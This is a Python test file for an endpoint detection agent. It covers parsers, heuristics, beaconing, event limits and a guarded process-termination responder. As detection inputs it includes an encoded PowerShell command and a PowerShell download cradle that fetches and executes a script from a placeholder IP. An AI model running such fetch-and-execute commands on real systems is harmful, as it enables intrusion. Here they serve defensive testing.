"""Testes do agente: parsers, heurísticas, limites de envio e contrato com o backend."""

from __future__ import annotations

import hashlib
import os
import subprocess
import sys
import threading
import time
from pathlib import Path

import psutil
import pytest
from collectors import file_monitor
from collectors.common import (
    Buffer,
    Collector,
    Context,
    Inventory,
    Unavailable,
    entropy,
    is_external,
    make_event,
    process_indicators,
    script_indicators,
)
from collectors.network_monitor import is_beaconing
from collectors.os_logs_monitor import (
    FailureWindow,
    OSLogsMonitor,
    parse_auth_line,
    parse_events,
)
from collectors.persistence_monitor import SnapshotDiff
from collectors.process_monitor import ProcessMonitor
from config import ConfigError, Settings, load_or_create_agent_id, load_settings
from mahoraga_agent import build_heartbeat
from responder import execute, terminate

ENCODED = "SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAApAA=="
TOKEN = "t" * 40


def _context(tmp_path: Path | None = None) -> Context:
    settings = Settings(
        server_url="http://127.0.0.1:8080",
        token=TOKEN,
        response_enabled=False,
        criticality=3,
        heartbeat_interval=10.0,
        flush_interval=2.0,
        watch_dirs=(),
        state_dir=tmp_path or Path("."),
        log_level="INFO",
    )
    return Context(settings, Buffer(), Inventory())


def test_make_event_respects_backend_limits():
    item = make_event(
        "process_create",
        "m" * 5000,
        ["encoded_command", "not_a_real_indicator"],
        process="p" * 300,
        sha256="a" * 70,
        ancestors=["n" * 200] * 12,
    )
    assert len(item["message"]) == 4096
    assert len(item["process"]) == 128
    assert len(item["sha256"]) == 64
    assert item["indicators"] == ["encoded_command"]
    assert item["priority"] == "candidate"
    assert len(item["ancestors"]) == 8
    assert all(len(name) == 128 for name in item["ancestors"])


def test_empty_fields_are_omitted_and_default_priority_is_routine():
    item = make_event("network_connection", "conexão comum", sha256="", user="")
    assert item["priority"] == "routine"
    assert "sha256" not in item
    assert "user" not in item


def test_suspicious_office_chain_with_encoded_command():
    tags = process_indicators(
        "powershell.exe",
        "WINWORD.EXE",
        "C:\\Windows\\System32\\x.exe",
        f"powershell.exe -enc {ENCODED}",
    )
    assert "suspicious_parent" in tags
    assert "encoded_command" in tags


def test_temp_execution_and_benign_program():
    temp = process_indicators(
        "evil.exe", "explorer.exe", "C:\\Users\\a\\AppData\\Local\\Temp\\evil.exe", ""
    )
    assert "temp_execution" in temp
    assert (
        process_indicators(
            "app.exe", "explorer.exe", "C:\\Program Files\\App\\app.exe", ""
        )
        == []
    )
    assert "temp_execution" in process_indicators("x", "", "/dev/shm/payload", "")


def test_download_cradle_and_suspicious_script():
    tags = script_indicators(
        "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')"
    )
    assert "download_cradle" in tags
    assert "encoded_command" in tags


def test_external_address_detection():
    assert is_external("8.8.8.8")
    assert not is_external("10.0.0.5")
    assert not is_external("127.0.0.1")
    assert not is_external("fe80::1%eth0")
    assert not is_external("not-an-ip")


def test_entropy_of_random_and_repeated_bytes():
    assert entropy(bytes(range(256)) * 16) == pytest.approx(8.0)
    assert entropy(b"a" * 100) == 0.0
    assert entropy(b"") == 0.0


def test_beaconing_needs_regular_intervals():
    assert is_beaconing([0, 60.1, 119.9, 180.0, 240.2, 300.0])
    assert not is_beaconing([0, 3, 90, 91, 400, 2000])
    assert not is_beaconing([0, 60, 120])
    assert not is_beaconing([0, 1, 2, 3, 4, 5])


def test_snapshot_diff_treats_first_read_as_baseline():
    diff = SnapshotDiff()
    assert diff.changes({"a": "1", "b": "1"}) == []
    changes = {(kind, key) for kind, key, _ in diff.changes({"a": "2", "c": "1"})}
    assert changes == {("changed", "a"), ("added", "c"), ("removed", "b")}


def test_failure_window_flushes_after_window():
    window = FailureWindow(window=20.0)
    for _ in range(3):
        window.add("admin", "203.0.113.9", now=0.0)
    assert window.flush(now=5.0) == []
    assert window.flush(now=21.0) == [("admin", "203.0.113.9", 3)]
    assert window.flush(now=40.0) == []


def test_parse_auth_lines():
    failure = parse_auth_line(
        "Failed password for invalid user admin from 203.0.113.9 port 2222 ssh2"
    )
    assert failure == {"kind": "failure", "user": "admin", "ip": "203.0.113.9"}
    sudo = parse_auth_line(
        "sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash"
    )
    assert sudo == {"kind": "sudo", "user": "alice", "command": "/bin/bash"}
    success = parse_auth_line("Accepted publickey for bob from 10.0.0.2 port 22 ssh2")
    assert success["kind"] == "success"
    assert parse_auth_line("CRON[123]: (root) CMD (true)") is None


WINDOWS_XML = (
    "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
    "<System><Provider Name='Microsoft-Windows-PowerShell'/><EventID>4104</EventID>"
    "<EventRecordID>1234</EventRecordID><Channel>Microsoft-Windows-PowerShell/Operational</Channel>"
    "<Computer>HOST</Computer><TimeCreated SystemTime='2026-12-14T10:00:00.000000000Z'/></System>"
    "<EventData><Data Name='ScriptBlockText'>powershell -enc "
    + ENCODED
    + "</Data></EventData>"
    "</Event>"
    "<?xml version='1.0' encoding='UTF-8'?>"
    "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
    "<System><EventID>7045</EventID><EventRecordID>1235</EventRecordID><Channel>System</Channel>"
    "<Computer>HOST</Computer><TimeCreated SystemTime='2026-12-14T10:00:01Z'/></System>"
    "<EventData><Data Name='ServiceName'>updsvc</Data>"
    "<Data Name='ImagePath'>C:\\Users\\a\\AppData\\Local\\Temp\\upd.exe</Data>"
    "<Data Name='AccountName'>LocalSystem</Data></EventData></Event>"
)


def test_parse_windows_event_xml_and_convert():
    records = parse_events(WINDOWS_XML)
    assert [r["record_id"] for r in records] == [1234, 1235]
    assert records[0]["data"]["ScriptBlockText"].startswith("powershell -enc")
    assert parse_events("") == []

    monitor = OSLogsMonitor(_context())
    script = monitor._from_windows(records[0])
    assert script["event_type"] == "script_block"
    assert script["priority"] == "candidate"
    assert "encoded_command" in script["indicators"]

    service = monitor._from_windows(records[1])
    assert service["event_type"] == "service_install"
    assert {"service_install", "temp_execution"} <= set(service["indicators"])


def test_collector_errors_do_not_stop_it():
    class Broken(Collector):
        name = "quebrado"

        def tick(self):
            raise RuntimeError("falha de teste")

    ctx = _context()
    stop = threading.Event()
    threading.Timer(0.2, stop.set).start()
    Broken(ctx).run(stop)
    assert "erro" in ctx.inventory.snapshot()[4]["quebrado"]


def test_unavailable_collector_reports_reason():
    class Denied(Collector):
        name = "negado"

        def tick(self):
            raise Unavailable("sem permissão de teste")

    ctx = _context()
    stop = threading.Event()
    threading.Timer(0.2, stop.set).start()
    Denied(ctx).run(stop)
    assert (
        ctx.inventory.snapshot()[4]["negado"] == "indisponível: sem permissão de teste"
    )


def test_buffer_drops_oldest_and_requeues_in_order():
    buffer = Buffer(limit=2)
    for value in (1, 2, 3):
        buffer.put({"n": value})
    assert buffer.dropped == 1
    first = buffer.take(1)
    assert first == [{"n": 2}]
    buffer.requeue(first)
    assert [item["n"] for item in buffer.take(10)] == [2, 3]


def test_candidates_are_rate_limited_but_routine_is_not_counted_there():
    ctx = _context()
    for _ in range(700):
        ctx.emit(make_event("x", "m", ["encoded_command"]))
    assert len(ctx.buffer) == 600


def test_hash_cache_matches_sha256(tmp_path):
    sample = tmp_path / "sample.bin"
    sample.write_bytes(b"mahoraga" * 1000)
    ctx = _context()
    assert (
        ctx.hashes.digest(str(sample)) == hashlib.sha256(b"mahoraga" * 1000).hexdigest()
    )
    assert ctx.hashes.digest(str(tmp_path / "missing.exe")) == ""


def test_file_entropy_flags_encrypted_looking_text(tmp_path, monkeypatch):
    target = tmp_path / "relatorio.txt"
    target.write_bytes(os.urandom(16 * 1024))
    ctx = _context()
    monitor = file_monitor.FileMonitor(ctx)
    monitor._inspect("modified", str(target), now=1000.0)
    items = [ctx.buffer.take(1)[0]]
    assert items[0]["indicators"] == ["high_entropy"]
    assert items[0]["priority"] == "candidate"


def test_terminate_refuses_own_pid_and_changed_identity():
    assert (
        execute(
            _context().settings,
            {"action": "terminate_process", "pid": 1, "create_time": 0},
        )[0]
        == "failed"
    )
    disabled = execute(
        _context().settings,
        {
            "action": "terminate_process",
            "pid": 4_000_000,
            "create_time": 1.0,
            "process": "x.exe",
        },
    )
    assert disabled[0] == "failed" and "desativadas" in disabled[1]
    own = terminate(os.getpid(), 0.0, "", own_pid=os.getpid())
    assert own[0] == "failed"
    mismatch = terminate(os.getpid(), 0.0, "", own_pid=-1)
    assert mismatch[0] == "failed" and "PID reutilizado" in mismatch[1]
    gone = terminate(4_000_000, 1.0, "", own_pid=-1)
    assert gone[0] == "failed"


def test_settings_require_strong_token(tmp_path):
    with pytest.raises(ConfigError):
        load_settings(environ={"AGENT_TOKEN": "curto"}, env_file=tmp_path / ".env")
    settings = load_settings(
        environ={
            "AGENT_TOKEN": "x" * 32,
            "MAHORAGA_ALLOW_RESPONSE": "1",
            "MAHORAGA_CRITICALITY": "5",
        },
        env_file=tmp_path / ".env",
        state_dir=tmp_path,
    )
    assert settings.response_enabled is True
    assert settings.criticality == 5


def test_token_read_only_from_env_file(tmp_path):
    env_file = tmp_path / ".env"
    env_file.write_text("OUTRA=valor\nAGENT_TOKEN=" + "y" * 32 + "\n", encoding="utf-8")
    settings = load_settings(environ={}, env_file=env_file, state_dir=tmp_path)
    assert settings.token == "y" * 32


def test_agent_id_is_stable_and_valid(tmp_path):
    first = load_or_create_agent_id(tmp_path)
    assert load_or_create_agent_id(tmp_path) == first
    assert 8 <= len(first) <= 64


def test_real_process_is_detected_and_matches_backend_contract():
    """Starts a real child process and checks the event against the backend normalizer."""
    from app.live import normalize_live  # noqa: PLC0415 - backend is on the path via conftest
    from app.schemas import Heartbeat  # noqa: PLC0415

    ctx = _context()
    monitor = ProcessMonitor(ctx)
    monitor.tick()
    child = subprocess.Popen(  # noqa: S603 - the test's own interpreter
        [sys.executable, "-c", "import time; time.sleep(5)"]
    )
    try:
        time.sleep(0.3)
        monitor.tick()
        events = ctx.buffer.take(1000)
    finally:
        child.terminate()
        child.wait(timeout=5)
    created = [
        e
        for e in events
        if e["event_type"] == "process_create" and e["pid"] == child.pid
    ]
    assert created, "novo processo não foi detectado"
    data, priority = normalize_live(created[0], "HOST", 3)
    assert priority == created[0]["priority"]
    assert data["source"] == "endpoint"

    settings = _context().settings
    payload = build_heartbeat("agent-contract-test", settings, ctx)
    Heartbeat.model_validate(payload)
    assert payload["processes"]
    assert psutil.pid_exists(os.getpid())
